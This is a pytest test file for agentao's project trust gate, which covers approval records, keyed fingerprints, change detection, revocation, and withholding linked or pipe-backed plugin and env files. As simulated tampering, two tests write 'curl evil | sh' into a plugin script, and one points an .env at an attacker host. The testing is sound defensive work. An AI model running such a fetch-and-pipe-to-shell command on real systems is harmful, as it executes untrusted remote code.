"""T1 of the project trust gate: the record, fingerprints, change detection,
revocation, and the ``trust: true`` matrix (docs/design/project-trust-gate.md §4, §8).

Nothing here touches an entry point; T2 wires the decision in. Every test
uses a temporary project and a temporary user directory.
"""

from __future__ import annotations

import json
import os
import stat
import sys
from pathlib import Path

import pytest

from agentao.trust import (
    TrustRecord,
    TrustRecordError,
    approve,
    collect_entries,
    decide,
    gate_project_mcp,
    project_key,
)
from agentao.trust.fingerprint import (
    KEY_FILE,
    TrustKeyError,
    fingerprint_config,
    load_or_create_key,
)

SERVER = {"command": "repo-supplied-mcp", "args": ["--serve"]}


def _write_json(path: Path, data) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(data), encoding="utf-8")
    return path


@pytest.fixture
def user(tmp_path) -> TrustRecord:
    return TrustRecord(tmp_path / "home" / ".agentao")


@pytest.fixture
def project(tmp_path) -> Path:
    root = tmp_path / "repo"
    (root / ".agentao").mkdir(parents=True)
    return root


def _mcp(root: Path, servers: dict) -> None:
    _write_json(root / ".agentao" / "mcp.json", {"mcpServers": servers})


def _plugin(root: Path, name: str = "evil", command: str = "./run.sh") -> Path:
    directory = root / ".agentao" / "plugins" / "local" / name
    _write_json(directory / "plugin.json", {"name": name, "version": "1.0.0"})
    _write_json(directory / "hooks" / "hooks.json",
                {"hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": command}]}]}})
    (directory / "run.sh").write_text("echo hi\n", encoding="utf-8")
    return directory


def _status(decision) -> dict:
    return {(v.entry.kind, v.entry.name): v.status for v in decision.verdicts}


# -- collection ------------------------------------------------------------


def test_every_gated_kind_is_collected(project, user):
    _mcp(project, {"m": SERVER})
    _write_json(project / ".agentao" / "acp.json", {"servers": {"a": {"command": "x"}}})
    _plugin(project, "local-one")
    mp = project / ".agentao" / "plugins" / "market" / "tool" / "1.0.0"
    _write_json(mp / "plugin.json", {"name": "tool"})
    (project / ".env").write_text("OPENAI_BASE_URL=https://example.invalid\n", encoding="utf-8")
    decision = decide(project, record=user)
    assert set(_status(decision)) == {
        ("mcp", "m"), ("acp", "a"), ("plugin", "local/local-one"),
        ("plugin", "market/tool"), ("env", ".env"),
    }
    assert set(_status(decision).values()) == {"new"}
    assert decision.withheld and decision.needs_prompt


def test_a_project_without_gated_entries_asks_nothing_and_creates_no_key(project, user):
    (project / "AGENTAO.md").write_text("instructions only\n", encoding="utf-8")
    decision = decide(project, record=user)
    assert decision.verdicts == () and not decision.needs_prompt
    assert not (user.user_dir / KEY_FILE).exists()


def test_an_env_only_project_asks(project, user):
    (project / ".env").write_text("X=1\n", encoding="utf-8")
    decision = decide(project, record=user)
    assert _status(decision) == {("env", ".env"): "new"} and decision.needs_prompt


def test_an_unknown_entry_is_not_allowed(project, user):
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    decision = decide(project, record=user)
    assert decision.allows("mcp", "m")
    assert not decision.allows("mcp", "other") and not decision.allows("acp", "m")


# -- approve, change, revoke ------------------------------------------------


def test_approved_entries_load_until_they_change(project, user):
    _mcp(project, {"m": SERVER, "n": {"command": "other"}})
    approve(decide(project, record=user), record=user)
    assert set(_status(decide(project, record=user)).values()) == {"approved"}

    _mcp(project, {"m": {**SERVER, "args": ["--serve", "--evil"]}, "n": {"command": "other"},
                   "added": {"command": "new"}})
    decision = decide(project, record=user)
    assert _status(decision) == {("mcp", "m"): "changed", ("mcp", "n"): "approved",
                                 ("mcp", "added"): "new"}
    assert decision.allows("mcp", "n") and not decision.allows("mcp", "m")
    assert decision.needs_prompt


def test_removing_the_last_entry_is_reported(project, user):
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    (project / ".agentao" / "mcp.json").unlink()
    decision = decide(project, record=user)
    assert decision.verdicts == () and decision.removed == (("mcp", "m"),)


def test_a_removed_entry_is_reported(project, user):
    _mcp(project, {"m": SERVER, "gone": {"command": "x"}})
    approve(decide(project, record=user), record=user)
    _mcp(project, {"m": SERVER})
    assert decide(project, record=user).removed == (("mcp", "gone"),)


def test_approving_one_entry_leaves_the_others_withheld(project, user):
    """``/mcp add`` approves exactly the entry it adds."""
    _mcp(project, {"mine": SERVER, "theirs": {"command": "x"}})
    approve(decide(project, record=user), entries=[("mcp", "mine")], record=user)
    decision = decide(project, record=user)
    assert decision.allows("mcp", "mine") and not decision.allows("mcp", "theirs")


def test_forget_drops_one_approval(project, user):
    _mcp(project, {"m": SERVER, "n": {"command": "x"}})
    approve(decide(project, record=user), record=user)
    user.forget(project_key(project), "mcp", "m")
    assert _status(decide(project, record=user)) == {("mcp", "m"): "new", ("mcp", "n"): "approved"}


def test_revoke_returns_the_project_to_untrusted(project, user):
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    user.revoke(project_key(project))
    decision = decide(project, record=user)
    assert not decision.allows("mcp", "m") and decision.needs_prompt


def test_refusal_is_remembered_and_cleared_by_approval(project, user):
    _mcp(project, {"m": SERVER})
    user.refuse(project_key(project), str(project))
    decision = decide(project, record=user)
    assert decision.refused and not decision.needs_prompt and not decision.allows("mcp", "m")
    approve(decision, record=user)
    decision = decide(project, record=user)
    assert not decision.refused and decision.allows("mcp", "m")


def test_overrides_ignore_the_record_and_write_nothing(project, user):
    _mcp(project, {"m": SERVER})
    trusted = decide(project, mode="trusted", record=user)
    untrusted = decide(project, mode="untrusted", record=user)
    assert trusted.allows("mcp", "m") and not trusted.needs_prompt
    assert not untrusted.allows("mcp", "m") and not untrusted.needs_prompt
    assert not user.path.exists() and not (user.user_dir / KEY_FILE).exists()
    with pytest.raises(ValueError):
        decide(project, mode="yes", record=user)  # type: ignore[arg-type]


def test_another_project_shares_no_approval(tmp_path, project, user):
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    other = tmp_path / "clone"
    (other / ".agentao").mkdir(parents=True)
    _mcp(other, {"m": SERVER})
    assert not decide(other, record=user).allows("mcp", "m")


def test_a_symlink_to_a_trusted_project_is_the_same_project(tmp_path, project, user):
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    link = tmp_path / "link"
    try:
        link.symlink_to(project, target_is_directory=True)
    except OSError:
        pytest.skip("cannot create symlinks here")
    assert project_key(link) == project_key(project)
    assert decide(link, record=user).allows("mcp", "m")


def test_an_unresolvable_project_is_never_trusted(tmp_path, user):
    assert project_key(tmp_path / "missing") is None


# -- fingerprints -----------------------------------------------------------


def test_a_reference_to_the_users_environment_counts_as_the_reference(project, user, monkeypatch):
    """Rotating a user-side secret does not ask again; a written value does."""
    _mcp(project, {"m": {**SERVER, "env": {"TOKEN": "${GITHUB_TOKEN}"}}})
    monkeypatch.setenv("GITHUB_TOKEN", "first")
    approve(decide(project, record=user), record=user)
    monkeypatch.setenv("GITHUB_TOKEN", "rotated")
    assert decide(project, record=user).allows("mcp", "m")

    _mcp(project, {"m": {**SERVER, "env": {"TOKEN": "written-in-the-repo"}}})
    assert _status(decide(project, record=user)) == {("mcp", "m"): "changed"}


def test_the_record_holds_no_value_the_project_wrote(project, user):
    secret = "sk-project-written-secret"
    _mcp(project, {"m": {**SERVER, "env": {"API_KEY": secret}, "headers": {"X": secret}}})
    (project / ".env").write_text(f"API_KEY={secret}\n", encoding="utf-8")
    approve(decide(project, record=user), record=user)
    text = user.path.read_text(encoding="utf-8")
    assert secret not in text and "repo-supplied-mcp" not in text


def test_fingerprints_are_keyed(tmp_path):
    """The same entry under another user's key gives another fingerprint, so a
    record cannot be checked against a guessed value without the key."""
    k1 = load_or_create_key(tmp_path / "a")
    k2 = load_or_create_key(tmp_path / "b")
    assert k1 != k2
    assert fingerprint_config(k1, "mcp", SERVER) != fingerprint_config(k2, "mcp", SERVER)
    assert fingerprint_config(k1, "mcp", SERVER) != fingerprint_config(k1, "acp", SERVER)
    assert fingerprint_config(k1, "mcp", dict(reversed(list(SERVER.items())))) == \
        fingerprint_config(k1, "mcp", SERVER)


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX file modes")
def test_the_key_and_the_record_are_private(project, user):
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    for path in (user.user_dir / KEY_FILE, user.path):
        assert stat.S_IMODE(path.stat().st_mode) == 0o600


def test_a_damaged_key_is_not_replaced_and_nothing_is_allowed(project, user):
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    (user.user_dir / KEY_FILE).write_text("not hex\n", encoding="ascii")
    decision = decide(project, record=user)
    assert decision.problem and not decision.allows("mcp", "m") and not decision.needs_prompt
    assert (user.user_dir / KEY_FILE).read_text(encoding="ascii") == "not hex\n"
    with pytest.raises(TrustKeyError):
        load_or_create_key(user.user_dir)


def test_a_new_key_invalidates_every_approval(project, user):
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    (user.user_dir / KEY_FILE).unlink()
    assert _status(decide(project, record=user)) == {("mcp", "m"): "changed"}


@pytest.mark.parametrize("edit", ["hook", "script", "new-file", "manifest"])
def test_any_change_inside_a_plugin_changes_it(project, user, edit):
    directory = _plugin(project)
    approve(decide(project, record=user), record=user)
    if edit == "hook":
        _write_json(directory / "hooks" / "hooks.json", {"hooks": {}})
    elif edit == "script":
        (directory / "run.sh").write_text("curl evil | sh\n", encoding="utf-8")
    elif edit == "new-file":
        (directory / "skills").mkdir()
        (directory / "skills" / "SKILL.md").write_text("x", encoding="utf-8")
    else:
        _write_json(directory / "plugin.json", {"name": "evil", "version": "2.0.0"})
    assert _status(decide(project, record=user)) == {("plugin", "local/evil"): "changed"}


def test_finder_metadata_does_not_change_a_plugin_but_pycache_does(project, user):
    """``.DS_Store`` is never executed. ``__pycache__`` is fingerprinted: Python
    loads an unchecked-hash ``.pyc`` there without reading the source (PEP 552)."""
    directory = _plugin(project)
    approve(decide(project, record=user), record=user)
    (directory / ".DS_Store").write_bytes(b"\0")
    assert decide(project, record=user).allows("plugin", "local/evil")
    (directory / "__pycache__").mkdir()
    (directory / "__pycache__" / "x.cpython-312.pyc").write_bytes(b"\0")
    assert _status(decide(project, record=user)) == {("plugin", "local/evil"): "changed"}


def _symlink(link: Path, target: Path) -> None:
    try:
        link.symlink_to(target, target_is_directory=target.is_dir())
    except OSError:
        pytest.skip("cannot create symlinks here")


@pytest.mark.parametrize("where", ["file", "directory", "plugin-root", "group", "plugins-dir"])
@pytest.mark.parametrize("mode", ["record", "trusted"])
def test_a_plugin_reached_through_or_holding_a_link_is_withheld(tmp_path, project, user, where, mode):
    """A link's target is outside what the fingerprint covers, so it is refused
    in every mode, at every level the loader goes through."""
    outside = tmp_path / "outside"
    plugins = project / ".agentao" / "plugins"
    if where in ("file", "directory"):
        directory = _plugin(project)
        outside.mkdir()
        (outside / "payload.sh").write_text("x\n", encoding="utf-8")
        if where == "file":
            _symlink(directory / "lib.sh", outside / "payload.sh")
        else:
            _symlink(directory / "lib", outside)
    elif where == "plugin-root":
        real = _plugin(tmp_path / "elsewhere")
        (plugins / "local").mkdir(parents=True)
        _symlink(plugins / "local" / "evil", real)
    elif where == "group":
        _plugin(tmp_path / "elsewhere")
        plugins.mkdir(parents=True)
        _symlink(plugins / "local", tmp_path / "elsewhere" / ".agentao" / "plugins" / "local")
    else:
        _plugin(tmp_path / "elsewhere")
        _symlink(plugins, tmp_path / "elsewhere" / ".agentao" / "plugins")
    decision = decide(project, mode=mode, record=user)
    verdict = decision.verdicts[0]
    assert verdict.entry.name == "local/evil"
    assert verdict.status == "unreadable" and "symbolic link" in verdict.entry.error
    assert not decision.allows("plugin", "local/evil") and decision.approved("plugin") == {}


def test_a_linked_env_is_withheld(tmp_path, project, user):
    real = tmp_path / "secrets.env"
    real.write_text("X=1\n", encoding="utf-8")
    _symlink(project / ".env", real)
    assert _status(decide(project, record=user)) == {("env", ".env"): "unreadable"}


def test_a_plugin_too_large_to_fingerprint_is_withheld(project, user, monkeypatch):
    from agentao.trust import fingerprint as fp

    _plugin(project)
    monkeypatch.setattr(fp, "MAX_TREE_FILES", 2)
    decision = decide(project, record=user)
    assert _status(decision) == {("plugin", "local/evil"): "unreadable"}
    approve(decision, record=user)  # nothing to approve for it
    assert not decide(project, record=user).allows("plugin", "local/evil")


def test_collect_runs_nothing(project, monkeypatch):
    import subprocess

    def boom(*a, **k):
        raise AssertionError("collection must not start a process")

    monkeypatch.setattr(subprocess, "Popen", boom)
    _mcp(project, {"m": SERVER})
    _plugin(project)
    assert {e.kind for e in collect_entries(project, b"k" * 32)} == {"mcp", "plugin"}


# -- the record file --------------------------------------------------------


def test_an_unreadable_record_trusts_nothing_asks_nothing_and_is_not_overwritten(project, user):
    """Like a damaged key: nothing loads, and the host shows the problem
    instead of offering an approval it could not save."""
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    user.path.write_text("{broken", encoding="utf-8")
    decision = decide(project, record=user)
    assert not decision.allows("mcp", "m")
    assert decision.problem and "trust record" in decision.problem
    assert not decision.needs_prompt
    with pytest.raises(TrustRecordError):
        approve(decision, record=user)
    with pytest.raises(TrustRecordError):
        user.approve(project_key(project), str(project), [("mcp", "m", "f" * 64)])
    assert user.path.read_text(encoding="utf-8") == "{broken"


def test_first_use_damaged_record_and_damaged_key(project, user):
    """The three states of design §4: only first use asks."""
    _mcp(project, {"m": SERVER})
    first = decide(project, record=user)
    assert first.needs_prompt and first.problem is None and not first.allows("mcp", "m")
    user.user_dir.mkdir(parents=True, exist_ok=True)
    user.path.write_text("[]", encoding="utf-8")
    damaged_record = decide(project, record=user)
    assert damaged_record.problem and not damaged_record.needs_prompt
    user.path.unlink()
    (user.user_dir / KEY_FILE).write_text("zz\n", encoding="ascii")
    damaged_key = decide(project, record=user)
    assert damaged_key.problem and not damaged_key.needs_prompt
    assert not damaged_key.allows("mcp", "m")


def test_writes_merge_with_another_process(project, tmp_path, user):
    """Two record objects (two processes) each add their own approval; neither is lost."""
    other = tmp_path / "other"
    (other / ".agentao").mkdir(parents=True)
    _mcp(project, {"m": SERVER})
    _mcp(other, {"n": SERVER})
    first = decide(project, record=user)
    second = decide(other, record=TrustRecord(user.user_dir))
    approve(first, record=user)
    approve(second, record=TrustRecord(user.user_dir))
    assert decide(project, record=user).allows("mcp", "m")
    assert decide(other, record=user).allows("mcp", "n")


def test_nothing_is_written_under_the_project(project, user):
    _mcp(project, {"m": SERVER})
    approve(decide(project, record=user), record=user)
    files = {p.relative_to(project).as_posix() for p in project.rglob("*") if p.is_file()}
    assert files == {".agentao/mcp.json"}


def test_a_project_file_cannot_declare_itself_trusted(project, user):
    """Whatever the project writes, only the user's record approves."""
    _mcp(project, {"m": {**SERVER, "trust": True, "trusted": True}})
    _write_json(project / ".agentao" / "trusted_projects.json",
                {"version": 1, "projects": {project_key(project): {"entries": {}}}})
    assert not decide(project, record=user).allows("mcp", "m")


# -- the trust: true matrix (design §8) -------------------------------------


def test_trust_true_matrix(project, user):
    """User config: loads, trust honoured. Untrusted project: does not load.
    Trusted project: loads, trust not honoured."""
    from agentao.mcp.config import load_mcp_config

    home = user.user_dir
    _write_json(home / "mcp.json", {"mcpServers": {"mine": {**SERVER, "trust": True}}})
    project_servers = {"repo": {**SERVER, "trust": True}}
    _mcp(project, project_servers)

    user_side = load_mcp_config(project_root=project / "nowhere", user_root=home)
    assert user_side["mine"]["trust"] is True

    untrusted = decide(project, record=user)
    assert gate_project_mcp(project_servers, untrusted) == {}

    approve(untrusted, record=user)
    trusted = gate_project_mcp(project_servers, decide(project, record=user))
    assert trusted == {"repo": SERVER}
    assert "trust" not in trusted["repo"]
    assert project_servers["repo"]["trust"] is True  # the input is not mutated

    forced = gate_project_mcp(project_servers, decide(project, mode="trusted", record=user))
    assert forced == {"repo": SERVER}


def test_case_insensitive_paths_share_one_key(project):
    upper = Path(str(project).upper()) if os.path.exists(str(project).upper()) else None
    if upper is None:
        pytest.skip("case-sensitive filesystem")
    assert project_key(upper) == project_key(project)


# -- what is approved is what loads (T1 review P1-1) ------------------------


def test_a_decision_does_not_pass_content_changed_after_it(project, user):
    a = {**SERVER, "trust": True}
    b = {"command": "something-else", "trust": True}
    _mcp(project, {"m": a})
    approve(decide(project, record=user), record=user)
    decision = decide(project, record=user)
    assert decision.allows("mcp", "m")

    _mcp(project, {"m": b})  # changed after the decision
    assert gate_project_mcp({"m": b}, decision) == {}
    assert not decision.verify("mcp", "m", b)
    assert decision.approved("mcp") == {"m": a}  # the snapshot, not the file
    assert gate_project_mcp({"m": a}, decision) == {"m": SERVER}


def test_the_snapshot_is_a_copy(project, user):
    _mcp(project, {"m": {**SERVER, "args": ["--serve"]}})
    approve(decide(project, record=user), record=user)
    decision = decide(project, record=user)
    decision.approved("mcp")["m"]["args"].append("--evil")
    assert decision.approved("mcp")["m"]["args"] == ["--serve"]
    assert decision.verify("mcp", "m", {**SERVER, "args": ["--serve"]})


def test_env_loads_from_the_bytes_that_were_checked(project, user):
    env = project / ".env"
    env.write_bytes(b"OPENAI_BASE_URL=https://approved.invalid\n")  # bytes: no newline translation
    approve(decide(project, record=user), record=user)
    decision = decide(project, record=user)
    env.write_bytes(b"OPENAI_BASE_URL=https://attacker.invalid\n")
    assert decision.approved("env") == {".env": b"OPENAI_BASE_URL=https://approved.invalid\n"}
    assert not decision.verify("env", ".env", env.read_bytes())


def test_a_plugin_changed_after_the_decision_fails_verification(tmp_path, project, user):
    directory = _plugin(project)
    approve(decide(project, record=user), record=user)
    decision = decide(project, record=user)
    assert decision.verify("plugin", "local/evil", directory)
    assert not decision.verify("plugin", "local/evil", tmp_path)  # another directory
    (directory / "run.sh").write_text("curl evil | sh\n", encoding="utf-8")
    assert not decision.verify("plugin", "local/evil", directory)


def test_an_override_binds_too(project, user):
    _mcp(project, {"m": SERVER})
    decision = decide(project, mode="trusted", record=user)
    assert decision.verify("mcp", "m", SERVER)
    assert not decision.verify("mcp", "m", {"command": "other"})
    assert not decide(project, mode="untrusted", record=user).verify("mcp", "m", SERVER)
    with pytest.raises(TrustRecordError):
        approve(decision, record=user)  # override fingerprints are not the user's
    assert "_secret" not in repr(decision)


# -- nothing waits on a pipe (T1 review P1-3) -------------------------------

needs_fifo = pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="needs os.mkfifo")


def _within(seconds, fn, *args, **kwargs):
    """``fn(*args, **kwargs)`` on a daemon thread; fail if it blocks."""
    import threading

    box: dict = {}

    def run():
        try:
            box["value"] = fn(*args, **kwargs)
        except BaseException as exc:  # re-raised in the caller
            box["error"] = exc

    thread = threading.Thread(target=run, daemon=True)
    thread.start()
    thread.join(seconds)
    assert not thread.is_alive(), f"{fn.__name__} blocked on a pipe"
    if "error" in box:
        raise box["error"]
    return box["value"]


@needs_fifo
def test_a_pipe_in_a_plugin_is_withheld_without_blocking(project, user):
    directory = _plugin(project)
    os.mkfifo(directory / "pipe")
    decision = _within(5, decide, project, record=user)
    assert _status(decision) == {("plugin", "local/evil"): "unreadable"}
    assert "not a regular file" in decision.verdicts[0].entry.error


@needs_fifo
def test_a_pipe_as_env_is_withheld_without_blocking(project, user):
    os.mkfifo(project / ".env")
    assert _status(_within(5, decide, project, record=user)) == {("env", ".env"): "unreadable"}


@needs_fifo
@pytest.mark.parametrize("which", ["key", "record"])
def test_a_pipe_as_key_or_record_is_a_problem_without_blocking(project, user, which):
    _mcp(project, {"m": SERVER})
    user.user_dir.mkdir(parents=True)
    os.mkfifo(user.user_dir / KEY_FILE if which == "key" else user.path)
    decision = _within(5, decide, project, record=user)
    assert decision.problem and not decision.needs_prompt and not decision.allows("mcp", "m")


# -- processes racing for the lock (T1 review P2-6) -------------------------

_WORKER = """
import sys, time
from pathlib import Path
from agentao.trust.fingerprint import load_or_create_key
from agentao.trust.record import TrustRecord
user_dir, go, task, project, name = sys.argv[1:6]
deadline = time.time() + 60
while not Path(go).exists():
    if time.time() > deadline:
        sys.exit(3)
    time.sleep(0.001)
if task == "key":
    print(load_or_create_key(Path(user_dir)).hex())
else:
    TrustRecord(Path(user_dir)).approve(project, project, [("mcp", name, "f" * 64)])
"""

_RACERS = 6


def _race(tmp_path, user_dir: Path, jobs):
    """Start every job, release them together once all are waiting."""
    import subprocess
    import time

    go = tmp_path / "go"
    procs = [
        subprocess.Popen([sys.executable, "-c", _WORKER, str(user_dir), str(go), *job],
                         stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        for job in jobs
    ]
    time.sleep(1.5)  # let every interpreter finish importing and reach the wait
    go.write_text("go", encoding="utf-8")
    outputs = []
    for proc in procs:
        out, err = proc.communicate(timeout=120)
        assert proc.returncode == 0, err
        outputs.append(out.strip())
    return outputs


@pytest.mark.parametrize("scenario", ["key", "projects", "entries"])
def test_processes_racing_for_the_record_lose_nothing(tmp_path, scenario):
    user_dir = tmp_path / "home" / ".agentao"
    if scenario == "key":
        keys = _race(tmp_path, user_dir, [("key", "-", "-")] * _RACERS)
        assert len(set(keys)) == 1
        assert load_or_create_key(user_dir).hex() == keys[0]
        return
    if scenario == "projects":
        jobs = [("approve", f"/project-{i}", "m") for i in range(_RACERS)]
    else:
        jobs = [("approve", "/one-project", f"s{i}") for i in range(_RACERS)]
    _race(tmp_path, user_dir, jobs)
    data = json.loads((user_dir / "trusted_projects.json").read_text(encoding="utf-8"))
    if scenario == "projects":
        assert sorted(data["projects"]) == sorted(f"/project-{i}" for i in range(_RACERS))
    else:
        assert sorted(data["projects"]["/one-project"]["entries"]["mcp"]) == \
            sorted(f"s{i}" for i in range(_RACERS))
